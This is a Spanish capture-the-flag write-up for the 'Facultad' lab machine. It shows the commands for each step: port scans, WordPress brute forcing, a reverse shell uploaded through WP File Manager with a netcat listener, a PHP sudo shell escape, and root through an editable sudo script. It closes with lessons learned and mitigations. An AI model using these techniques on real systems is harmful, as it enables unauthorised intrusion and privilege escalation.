## Información General

| Campo             | Valor                             |
| ----------------- | --------------------------------- |
| Plataforma        | TheHackersLabs                    |
| Máquina           | Facultad                          |
| IP                | 192.168.241.201                   |
| Hostname          | facultad.thl                      |
| Sistema operativo | Debian 12 (kernel 6.1.0-26-amd64) |
| Dificultad        | Facil                             |
| Objetivos         | `user.txt`, `root.txt`            |
| Autor             | elc0ket                           |

---
## Resumen del Ataque

La máquina expone un WordPress en `/education/` con credenciales débiles, lo que permitió acceder al panel de administración y subir una reverse shell mediante el plugin WP File Manager. Desde `www-data`, un permiso `sudo` sobre `/usr/bin/php` como usuario `gabri` dio acceso a su cuenta. Una contraseña de `vivian` estaba almacenada en un archivo Brainfuck en el buzón de correo de `gabri`. Por último, `vivian` podía ejecutar sin contraseña un script editable que daba una shell root.

---
## Técnicas Usadas

- Escaneo de puertos y enumeración de servicios (Nmap)
- Enumeración de directorios (dirsearch)
- Esteganografía (steghide)
- Enumeración y fuerza bruta contra WordPress (WPScan)
- Subida de web shell mediante plugin vulnerable (WP File Manager)
- Escalada de privilegios mediante `sudo` (GTFOBins: PHP)
- Descifrado de Brainfuck
- Escalada a root mediante script editable con permiso `sudo` NOPASSWD

---
## Desarrollo

1. Reconocimiento de puertos

```
sudo nmap -p- -sS --open --min-rate 5000 -vvv -n -Pn -oN port 192.168.241.201
```

![](images/IMG-20261105185505329.png)

```
nmap -p 22,80 -sC -sV -oN allport 192.168.241.201
```

![](images/IMG-20261105185505581.png)

2. Enumeración web

```
http://192.168.241.201/
```

![](images/IMG-20261105185505761.png)

```
dirsearch -u http://192.168.241.201/ --exclude-status 403,404,500 -e php,txt,html
```

![](images/IMG-20261105185505948.png)

El directorio `/images/` tenía listado de archivos habilitado y contenía `facultad.jpg`.

```
http://192.168.241.201/images/
```

![](images/IMG-20261105185506118.png)

3. Esteganografía (pista descartada en primera lectura)

```
wget http://192.168.241.201/images/facultad.jpg
```

```
steghide extract -sf facultad.jpg 
```

![](images/IMG-20261105185506298.png)

Se extrajo `mensaje.txt`:

```
cat mensaje.txt                       
```

![](images/IMG-20261105185506468.png)

El mensaje no aportaba credenciales directas, pero confirmaba los usuarios `gabri` y `vivian` y sugería que había material útil en el correo de `gabri`, que se abordó más adelante.

4. Descubrimiento de virtual host

```
http://192.168.241.201/education/
```

![](images/IMG-20261105185506617.png)

En el código fuente de `/education/` aparecía:

![](images/IMG-20261105185506792.png)

Se añadió la entrada al archivo `/etc/hosts` para resolver `facultad.thl` hacia la IP objetivo.

```
dirsearch -u http://facultad.thl/education/ --exclude-status 403,404,500 -e php,txt,html
```

![](images/IMG-20261105185506943.png)

Se confirmó que se trataba de WordPress. El archivo `wp-config.php` respondió con 200 pero sin contenido (0B), por lo que no era aprovechable.

```
http://facultad.thl/education/wp-login.php
```

![](images/IMG-20261105185507198.png)

```
 wpscan --url http://192.168.241.201/education/ --enumerate u,vp
```

![](images/IMG-20261105185507349.png)

Se identificó el usuario `facultad`.

```
wpscan --url http://192.168.241.201/education/ --passwords /usr/share/wordlists/rockyou.txt --usernames facultad
```

![](images/IMG-20261105185507527.png)

Credenciales válidas: **facultad : asdfghjkl**

6. Acceso inicial mediante WP File Manager

Con acceso al panel de administración, se instaló el plugin **WP File Manager** y se subió la reverse shell de Pentestmonkey a la carpeta `/education`.

![](images/IMG-20261105185507710.png)

![](images/IMG-20261105185507892.png)

```
nc -lvnp 1234 
```

![](images/IMG-20261105185508083.png)

```
http://facultad.thl/education/shell.php
```

```
└─$ nc -lvnp 1234  
```

![](images/IMG-20261105185508258.png)

Se estabilizó la TTY:

```
script /dev/null -c bash
ctrl+Z
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 33 columns 144
```

7. Enumeración local y escalada a `gabri`

```
www-data@TheHackersLabs-facultad:/$ grep sh /etc/passwd
```

![](images/IMG-20261105185508491.png)

```
www-data@TheHackersLabs-facultad:/$ sudo -l
```

![](images/IMG-20261105185508714.png)

Se consultó GTFOBins, donde PHP permite ejecutar comandos del sistema. Se usó `sudo` para ejecutar una shell como `gabri`:

```
www-data@TheHackersLabs-facultad:/$ sudo -u gabri /usr/bin/php -r "system('/bin/bash');"
```

```
gabri@TheHackersLabs-facultad:/$ whoami
```

![](images/IMG-20261105185508933.png)

8. Flag de usuario (vivian)

```
gabri@TheHackersLabs-facultad:/home$ cd vivian/
```

```
gabri@TheHackersLabs-facultad:/home/vivian$ cat user.txt 
```

![](images/IMG-20261105185509105.png)

9. Credencial de vivian en el buzón de gabri

Dentro de `/var/mail/gabri` había un archivo oculto:

```
gabri@TheHackersLabs-facultad:/tmp$ cd /var
gabri@TheHackersLabs-facultad:/var$ cd mail
gabri@TheHackersLabs-facultad:/var/mail$ cd gabri/
```

```
gabri@TheHackersLabs-facultad:/var/mail/gabri$ cat .password_vivian.bf
```

![](images/IMG-20261105185509355.png)

https://www.dcode.fr

![](images/IMG-20261105185509523.png)

El nombre y el contenido indicaban Brainfuck. Se decodificó con dCode.fr, obteniendo la contraseña `lapatrona2025`.

```
ssh vivian@192.168.241.201
```

10. Escalada a root

```
vivian@TheHackersLabs-facultad:~$ sudo -l
```

![](images/IMG-20261105185509760.png)

```
vivian@TheHackersLabs-facultad:~$ cd /opt
vivian@TheHackersLabs-facultad:/opt$ cd vivian/
vivian@TheHackersLabs-facultad:/opt/vivian$ ls -la
````

![](images/IMG-20261105185510003.png)

El script pertenece a `vivian`, por lo que es modificable. Se reemplazó su contenido:

```
vivian@TheHackersLabs-facultad:/opt/vivian$ nano script.sh 
```

![](images/IMG-20261105185510242.png)

```
vivian@TheHackersLabs-facultad:/opt/vivian$ sudo /opt/vivian/script.sh
```

```
root@TheHackersLabs-facultad:/opt/vivian# cd /root
root@TheHackersLabs-facultad:~# cat root.txt 
```

![](images/IMG-20261105185510519.png)

---
## Lecciones Aprendidas

- Las contraseñas débiles en WordPress siguen siendo un vector de entrada muy efectivo, sobre todo si el login no tiene límite de intentos.
- Los plugins de gestión de archivos pueden convertirse en una vía de ejecución de código si se pueden subir archivos sin restricciones.
- Un permiso `sudo` sobre un intérprete (PHP, Python, etc.) equivale a una shell completa; conviene consultar GTFOBins siempre que aparezca uno.
- Almacenar credenciales en archivos de correo o en archivos ocultos, aunque estén codificados, no es un mecanismo de protección.
- Un script con permiso `sudo` que sea editable por el usuario que lo ejecuta es una escalada directa a root.
- Pistas que no dan resultado de inmediato (como la esteganografía) pueden aportar contexto útil para pasos posteriores, como los nombres de usuario.

---
## Medidas de Mitigación

- Aplicar contraseñas robustas y limitar los intentos de login en WordPress (fail2ban, plugins de seguridad o 2FA).
- Mantener WordPress y sus plugins actualizados, y eliminar los que no se usen, como WP File Manager.
- Deshabilitar el listado de directorios en Apache (`Options -Indexes`).
- Revisar las reglas de `sudoers` y aplicar el principio de mínimo privilegio. No conceder `sudo` sobre intérpretes como PHP.
- Impedir que los usuarios modifiquen scripts que se ejecutan con privilegios elevados (permisos y propiedad correctos).
- No almacenar credenciales en buzones de correo ni en archivos del sistema, y usar un gestor de contraseñas.
- Eliminar información sensible de los comentarios y del código fuente de las páginas públicas.
